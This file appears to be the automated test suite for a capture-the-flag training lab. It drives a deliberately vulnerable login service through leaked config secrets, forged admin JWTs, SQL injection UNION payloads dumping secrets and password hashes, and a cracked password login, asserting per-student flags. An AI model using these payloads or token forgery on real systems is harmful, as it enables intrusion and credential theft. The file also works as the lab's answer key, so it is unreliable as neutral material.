'use strict';
// npm test — boots the AuthVault lab with a CTF Watch key and drives the whole exploit chain,
// asserting each per-student flag matches the Watch formula, plus the key vuln behaviours.
const { test, before, after } = require('node:test');
const assert = require('node:assert');
const crypto = require('node:crypto');
const path = require('node:path');
const { spawn } = require('node:child_process');
const { JWT_SECRET, PASSWORD_PEPPER } = require('../config');

const KEY = crypto.randomBytes(32).toString('hex');
const PORT = 4600 + Math.floor(Math.random() * 300);
const BASE = `http://127.0.0.1:${PORT}`;
const hmac = (t) => crypto.createHmac('sha256', KEY).update(t).digest('hex');
const expected = (id, base, rid) => `FLAG{${base}_${hmac(`v1|${id}|${rid}`).slice(0, 12)}}`;
const signed = (rid, ts = Date.now()) => ({
  'X-CTFW-Student': encodeURIComponent(rid),
  'X-CTFW-Ts': String(ts),
  'X-CTFW-Sig': hmac(`v1|${rid}|${ts}`),
});
const b64url = (s) => Buffer.from(s).toString('base64url');
function forge(role, secret = JWT_SECRET, username = 'attacker') {
  const data = b64url(JSON.stringify({ alg: 'HS256', typ: 'JWT' })) + '.' + b64url(JSON.stringify({ sub: 99, username, role }));
  return data + '.' + crypto.createHmac('sha256', secret).update(data).digest('base64url');
}
const md5 = (s) => crypto.createHash('md5').update(s).digest('hex');

let child;
before(async () => {
  child = spawn(process.execPath, [path.join(__dirname, '..', 'server.js')], {
    env: { ...process.env, PORT: String(PORT), CTFW_FLAG_KEY: KEY, SECURE: '' },
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  await new Promise((resolve, reject) => {
    child.stdout.on('data', (d) => String(d).includes('Flags:') && resolve());
    child.on('exit', (c) => reject(new Error(`server exited ${c}`)));
  });
});
after(() => child && child.kill());

async function call(method, url, { headers = {}, token, body } = {}) {
  const h = { ...headers };
  if (token) h.Authorization = `Bearer ${token}`;
  if (body) h['Content-Type'] = 'application/json';
  const r = await fetch(BASE + url, { method, headers: h, body: body && JSON.stringify(body) });
  const text = await r.text();
  let json = null; try { json = JSON.parse(text); } catch {}
  return { status: r.status, text, json };
}

test('F1 — exposed /dev/backup leaks config.js (secrets + flag)', async () => {
  const idx = await call('GET', '/dev/backup/');
  assert.ok(idx.text.includes('config.js') && idx.text.includes('Index of /dev/backup'), 'autoindex lists files');
  const cfg = await call('GET', '/dev/backup/config.js', { headers: signed('S-101') });
  assert.ok(cfg.text.includes('JWT_SECRET') && cfg.text.includes('PASSWORD_PEPPER'), 'secrets exposed');
  const m = cfg.text.match(/FLAG\{[^}]+\}/);
  assert.strictEqual(m && m[0], expected(1, 'misconfig_exposed_config', 'S-101'));
});

test('F2 — forged admin JWT (leaked secret) reaches the admin area', async () => {
  const token = forge('admin');
  const r = await call('GET', '/api/admin', { headers: signed('S-101'), token });
  assert.strictEqual(r.status, 200);
  assert.strictEqual(r.json.flag, expected(2, 'crypto_jwt_forge_admin', 'S-101'));
});

test('F3 — Swagger left on in prod, admin only', async () => {
  const noAuth = await call('GET', '/api-docs');
  assert.strictEqual(noAuth.status, 401, 'swagger blocked without a token');
  const r = await call('GET', '/api-docs', { headers: signed('S-101'), token: forge('admin') });
  assert.strictEqual(r.status, 200);
  assert.ok(r.text.includes(expected(3, 'misconfig_swagger_exposed', 'S-101')), 'flag in openapi doc');
  assert.ok(r.text.includes('/api/admin/search'), 'docs reveal the injectable endpoint');
});

test('F4 — SQL injection in admin search dumps the secrets table', async () => {
  const token = forge('admin');
  const q = encodeURIComponent("zz%' UNION SELECT id, label, value, 'x' FROM secrets--");
  const r = await call('GET', `/api/admin/search?q=${q}`, { headers: signed('S-101'), token });
  assert.strictEqual(r.status, 200);
  const row = (r.json.results || []).find((x) => x.username === 'flag');
  assert.ok(row && row.display_name === expected(4, 'sqli_user_table_dump', 'S-101'), 'flag row dumped');
});

test('SQLi also dumps the md5(pepper+pw) hashes (sets up F5)', async () => {
  const token = forge('admin');
  const q = encodeURIComponent("zz%' UNION SELECT id, username, password_md5, role FROM users--");
  const r = await call('GET', `/api/admin/search?q=${q}`, { headers: signed('S-101'), token });
  const mj = (r.json.results || []).find((x) => x.username === 'mjones');
  assert.ok(mj, 'mjones row present');
  assert.strictEqual(mj.display_name, md5(PASSWORD_PEPPER + 'sunshine'), 'hash = md5(pepper+sunshine)');
});

test('F5 — cracked victim password logs in and yields the flag', async () => {
  const r = await call('POST', '/api/login', { headers: signed('S-101'), body: { username: 'mjones', password: 'sunshine' } });
  assert.strictEqual(r.status, 200);
  assert.ok(r.json.token, 'got a session token');
  assert.strictEqual(r.json.flag, expected(5, 'crypto_weak_hash_cracked', 'S-101'));
});

test('two students get different flags; unsigned requests get the dev flag', async () => {
  const a = await call('GET', '/dev/backup/config.js', { headers: signed('S-101') });
  const b = await call('GET', '/dev/backup/config.js', { headers: signed('S-102') });
  assert.notStrictEqual(a.text.match(/FLAG\{[^}]+\}/)[0], b.text.match(/FLAG\{[^}]+\}/)[0]);
  const dev = await call('GET', '/api/admin', { token: forge('admin') });
  assert.strictEqual(dev.json.flag, 'FLAG{crypto_jwt_forge_admin}');
});

test('a token forged with the WRONG secret is rejected', async () => {
  const r = await call('GET', '/api/admin', { token: forge('admin', 'not-the-real-secret') });
  assert.strictEqual(r.status, 401);
});

test('the landing page is wired to the login API', async () => {
  const r = await call('GET', '/');
  assert.ok(r.text.includes('<form id="login"'), 'has a login form');
  assert.ok(r.text.includes("fetch('/api/login'"), 'form posts to /api/login');
});

test('the backup folder is a direct wordlist entry (single-level fuzz, no recursion)', async () => {
  const fs = require('node:fs'); const p = require('node:path');
  const list = fs.readFileSync(p.join(__dirname, '..', 'wordlists', 'dir-list.txt'), 'utf8').split(/\r?\n/);
  assert.ok(list.includes('dev/backup'), 'dir-list.txt contains dev/backup');
  const r = await call('GET', '/dev/backup'); // exactly what `ffuf -w dir-list.txt -u host/FUZZ` requests
  assert.strictEqual(r.status, 200);
  assert.ok(r.text.includes('Index of /dev/backup'));
});

test('brute force is a dead end: no wordlist pair logs in, and the login rate-limits', async () => {
  const pws = ['123456', 'password', 'qwerty', 'letmein', 'admin123', 'welcome', 'dragon', 'monkey', 'trustno1', 'abc123'];
  let sawLock = false;
  for (const pw of pws) {
    for (const user of ['admin', 'mjones']) {
      const r = await call('POST', '/api/login', { body: { username: user, password: pw } });
      assert.notStrictEqual(r.status, 200, `${user}/${pw} must not log in`);
      if (r.status === 429) sawLock = true;
    }
  }
  assert.ok(sawLock, 'rate limit (429) kicked in during the run');
});
